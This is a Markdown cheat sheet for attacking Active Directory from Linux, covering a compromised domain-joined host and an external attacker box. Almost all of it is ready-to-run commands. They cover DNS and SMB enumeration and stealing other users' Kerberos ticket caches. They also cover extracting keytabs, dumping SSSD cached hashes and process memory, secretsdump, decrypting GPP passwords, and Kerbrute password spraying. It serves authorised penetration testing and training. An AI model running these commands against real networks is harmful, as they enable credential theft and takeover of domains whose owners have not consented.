# Linux in Active Directory

Reference for both **Scenario A** (enumerating and escalating from a compromised domain-joined Linux host) and **Scenario B** (enumerating and attacking an Active Directory domain from a Linux attacker host).

---

## 1. Scenarios & Key Information

| Scenario | Starting Position | Key Assets / Tools |
|---|---|---|
| **A — Domain-Joined Linux** | Shell on an AD-joined Linux host | `/etc/krb5.conf`, `/etc/sssd/sssd.conf`, `/etc/krb5.keytab`, `/tmp/krb5cc_*`, SSSD cache (`cache_<DOMAIN>.ldb`), `realm`, `wbinfo`, `net ads` |
| **B — Linux Attack Box** | External / internal Linux host targeting AD | `dig`/`dnsrecon`/`fierce`, `nxc`, `impacket-*`, `ldapsearch`, `windapsearch`, `rpcclient`, `kerbrute`, `bloodhound-python`, `enum4linux-ng`, `certipy` |

Collect early: Domain FQDN (`<DOMAIN>`), NetBIOS name, DC IP (`<DC_IP>`), DC FQDN (`<DC_FQDN>`), Domain SID (`S-1-5-21-...`), and forest/child domains.

---

## 2. Passive Recon & DNS Enumeration

```bash
# Identify DC & domain config locally
cat /etc/resolv.conf
cat /etc/hosts
realm list
cat /etc/sssd/sssd.conf
cat /etc/samba/smb.conf
cat /etc/krb5.conf

# DNS SRV records (LDAP, Kerberos, kpasswd, Global Catalog, all DCs)
nslookup -type=SRV _ldap._tcp.<DOMAIN>
nslookup -type=SRV _kerberos._tcp.<DOMAIN>
nslookup -type=SRV _kpasswd._tcp.<DOMAIN>
nslookup -type=SRV _gc._tcp.<DOMAIN>
dig SRV _ldap._tcp.dc._msdcs.<DOMAIN> @<DC_IP>
dig SRV _kerberos._tcp.dc._msdcs.<DOMAIN> @<DC_IP>
dig SRV _ldap._tcp.gc._msdcs.<DOMAIN> @<DC_IP>

# DNS zone records & zone transfer (AXFR)
dig any <DOMAIN> @<DC_IP>
dig NS <DOMAIN> @<DC_IP>
dig SOA <DOMAIN> @<DC_IP>
dig MX <DOMAIN> @<DC_IP>
dig axfr <DOMAIN> @<DC_IP>

# Host discovery & DC port scan
nmap -sn <INTERNAL_CIDR>
nmap -sV -p 53,88,135,139,389,443,445,464,636,3268,3269,5985,5986,9389 <DC_IP>
nmap -sV -sC -p- --min-rate 5000 <DC_IP> -oA dc_scan

# Automated DNS tools & reverse sweep
dnsenum --dnsserver <DC_IP> --enum -p 0 -s 0 <DOMAIN>
dnsrecon -d <DOMAIN> -n <DC_IP> -t axfr
dnsrecon -d <DOMAIN> -n <DC_IP> -t std
dnsrecon -d <DOMAIN> -n <DC_IP> -t brt -D <WORDLIST>
fierce --domain <DOMAIN> --dns-servers <DC_IP>
```

---

## 3. Domain-Joined Linux Enumeration (Scenario A)

```bash
# Domain membership & PAM/NSS config
realm list
cat /etc/pam.d/common-auth

# Domain users & groups resolved locally via NSS/SSSD
getent passwd
getent passwd | grep -v 'nologin\|false'
id '<USERNAME>@<DOMAIN>'
id '<NETBIOS>\<USERNAME>'
getent group
getent group 'domain admins'

# Winbind enumeration
wbinfo --all-domains
wbinfo -D '<DOMAIN>'
wbinfo -u
wbinfo -g
wbinfo -t
wbinfo -a '<NETBIOS>\<USERNAME>'

# Samba net ads / net rpc commands
net ads info
net ads lookup
net ads user
net ads group
net ads testjoin
net rpc group list -U '<USERNAME>'
net rpc user list -U '<USERNAME>'

# Sudoers & SSSD LDAP sudo rules
sudo -l
cat /etc/sudoers
ls /etc/sudoers.d/
grep -A10 'sudo' /etc/sssd/sssd.conf
```

---

## 4. Ticket caches, Keytabs & SSSD Credential Hunting

```bash
# 1. Active Kerberos ticket caches (.ccache)
klist
klist -l
klist -e
ls -la /tmp/krb5cc_*
find / /var/lib/sss/db/ -name '*.ccache' 2>/dev/null

# Reuse another user's ccache (if readable)
cp /tmp/krb5cc_1000 /tmp/stolen.ccache
export KRB5CCNAME=/tmp/stolen.ccache
klist
impacket-smbclient -k -no-pass '<DOMAIN>/<USERNAME>@<DC_FQDN>'
impacket-secretsdump -k -no-pass '<DC_FQDN>'

# 2. Keytab files (machine & service accounts)
find / -name '*.keytab' 2>/dev/null
ls -la /etc/krb5.keytab /etc/security/ /var/lib/sss/
# Common paths: /etc/krb5.keytab, /etc/http.keytab, /etc/httpd/conf/krb5.keytab, /var/lib/pgsql/data/krb5.keytab
klist -kte /etc/krb5.keytab
python3 keytabextract.py /etc/krb5.keytab

# Authenticate using machine or service keytab (no password needed)
kinit -k -t /etc/krb5.keytab '<TARGET_COMPUTER>$@<UPPER_DOMAIN>'
kinit -k -t /etc/http.keytab 'HTTP/<TARGET_HOST>@<UPPER_DOMAIN>'

# 3. SSSD cached offline credentials
ls -la /var/lib/sss/db/
ldbsearch -H /var/lib/sss/db/cache_<DOMAIN>.ldb -b '' '(objectClass=user)'
tdbdump /var/lib/sss/db/cache_<DOMAIN>.ldb | grep -A5 'cachedPassword'
strings /var/lib/sss/db/cache_<DOMAIN>.ldb | grep -i 'password\|hash'
python3 sssd2hashcat.py /var/lib/sss/db/cache_<DOMAIN>.ldb

# 4. General Linux credential hunting (history, configs, LDAP, containers, env, memory)
grep -i 'pass\|password\|cred\|secret\|key\|token' ~/.bash_history ~/.zsh_history 2>/dev/null
find / -name '*.conf' -o -name '*.config' -o -name '*.cfg' 2>/dev/null | xargs grep -il 'password\|passwd\|secret\|key' 2>/dev/null
find / -name 'wp-config.php' -o -name 'database.yml' -o -name 'settings.py' -o -name '.env' 2>/dev/null
find / -name 'id_rsa' -o -name 'id_ed25519' -o -name '*.kdbx' -o -name '*.kubeconfig' 2>/dev/null
cat /etc/ldap/ldap.conf /etc/openldap/ldap.conf 2>/dev/null
env | grep -i 'pass\|secret\|key\|token\|cred'
# With root on SSSD/sshd process:
gcore -o /tmp/sssd_dump $(pgrep sssd)
```

---

## 5. Attacking AD from Linux (Scenario B)

### SMB, GPP & RPC Enumeration

```bash
# smbclient / smbmap (null & authenticated)
smbclient -L //<DC_IP> -N
smbclient -L //<DC_IP> -U '<NETBIOS>\<USERNAME>%<PASSWORD>'
smbmap -H <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -d '<NETBIOS>' -R SYSVOL
smbmap -H <DC_IP> -u '<USERNAME>' -H '<NT_HASH>' -d '<NETBIOS>'

# Mount SYSVOL & decrypt GPP cpassword (CVE-2014-1812)
mount -t cifs //<DC_IP>/SYSVOL /mnt/smb -o username='<USERNAME>',password='<PASSWORD>',domain='<NETBIOS>'
grep -rn 'cpassword' /mnt/smb/ 2>/dev/null
gpp-decrypt '<CPASSWORD>'
impacket-Get-GPPPassword -dc-ip <DC_IP> '<NETBIOS>/<USERNAME>:<PASSWORD>'

# Nmap SMB scripts
nmap --script smb-enum-domains,smb-enum-groups,smb-enum-sessions,smb-enum-shares,smb-enum-users -p 445 <DC_IP>
nmap --script smb-vuln-*,smb-security-mode -p 445 <DC_IP>

# enum4linux-ng & nullinux
enum4linux-ng -A <DC_IP> -oJ output.json
enum4linux-ng -u '<USERNAME>' -p '<PASSWORD>' <DC_IP>
nullinux -u '<USERNAME>' -p '<PASSWORD>' <DC_IP>

# rpcclient & RID cycling
rpcclient -U '' -N <DC_IP>
rpcclient -U '<USERNAME>%<PASSWORD>' <DC_IP>
rpcclient -U '<USERNAME>%<NT_HASH>' --pw-nt-hash <DC_IP>
# Inside rpcclient: querydominfo, lsaquery, enumdomains, enumdomusers, queryuser 0x1f4,
# getdompwinfo, enumdomgroups, querygroupmem <RID>, enumalsgroups builtin, netshareenumall,
# lsaenumsid, lookupsids <SID>, lookupnames <NAME>, enumprinters
impacket-lookupsid anonymous@<DC_IP>
impacket-lookupsid '<NETBIOS>/<USERNAME>:<PASSWORD>@<DC_IP>'
impacket-rpcdump '<NETBIOS>/<USERNAME>:<PASSWORD>@<DC_IP>'
```

### Kerberos, LDAP, NetExec, Impacket & BloodHound

```bash
# Kerbrute (no-creds user enum & password spray)
kerbrute userenum -d '<DOMAIN>' --dc <DC_IP> <USERS_FILE>
kerbrute passwordspray -d '<DOMAIN>' --dc <DC_IP> <USERS_FILE> '<PASSWORD>'
kerbrute bruteuser -d '<DOMAIN>' --dc <DC_IP> <WORDLIST> '<TARGET_USER>'

# windapsearch
python3 windapsearch.py -d '<DOMAIN>' -u '<USERNAME>@<DOMAIN>' -p '<PASSWORD>' -U --da -C -G
python3 windapsearch.py -d '<DOMAIN>' -u '<USERNAME>' --nt-hash '<NT_HASH>' -U
```

> For complete tool references, see:
> - **Raw `ldapsearch` queries & UAC filters:** [AD LDAP Search Queries](ldap-queries.md)
> - **NetExec (`nxc`) protocol enum & spraying:** [NetExec (`nxc`)](netexec.md)
> - **BloodHound Linux collection (`bloodhound-python`):** [BloodHound & SharpHound](bloodhound.md)
> - **AS-REP / Kerberoasting / Tickets / Relay / ADCS:** [AS-REP Roasting](asreproasting.md), [Kerberoasting](kerberoasting.md), [Kerberos Ticket Attacks](kerberos-tickets.md), [NTLM Relay Attacks](ntlm-relay.md), [ADCS Attacks](adcs.md)

---

## 6. Master Linux → AD Quick Reference

| Step | Action | Canonical Command / Tool |
|---|---|---|
| **1. Passive / DNS** | Find DC & domain | `cat /etc/resolv.conf`, `dig SRV _ldap._tcp.dc._msdcs.<DOMAIN> @<DC_IP>`, `dig axfr` |
| **2. No-Creds Enum** | Enumerate users | `kerbrute userenum`, `impacket-lookupsid anonymous@<DC_IP>`, `enum4linux-ng -A`, `rpcclient -U '' -N` |
| **3. Auth Enum** | Shares, LDAP, Graph | `nxc smb --shares --users --pass-pol`, `ldapsearch`, `bloodhound-python -c All --zip`, `gpp-decrypt` |
| **4. Kerberos / Relay** | Crack & relay | `impacket-GetNPUsers`, `impacket-GetUserSPNs`, `impacket-ntlmrelayx`, `certipy find -vulnerable` |
| **5. Domain-Joined Extras** | Loot host creds | `realm list`, `ls /tmp/krb5cc_*`, `klist -kte /etc/krb5.keytab`, `sssd2hashcat.py`, `kinit -k -t` |
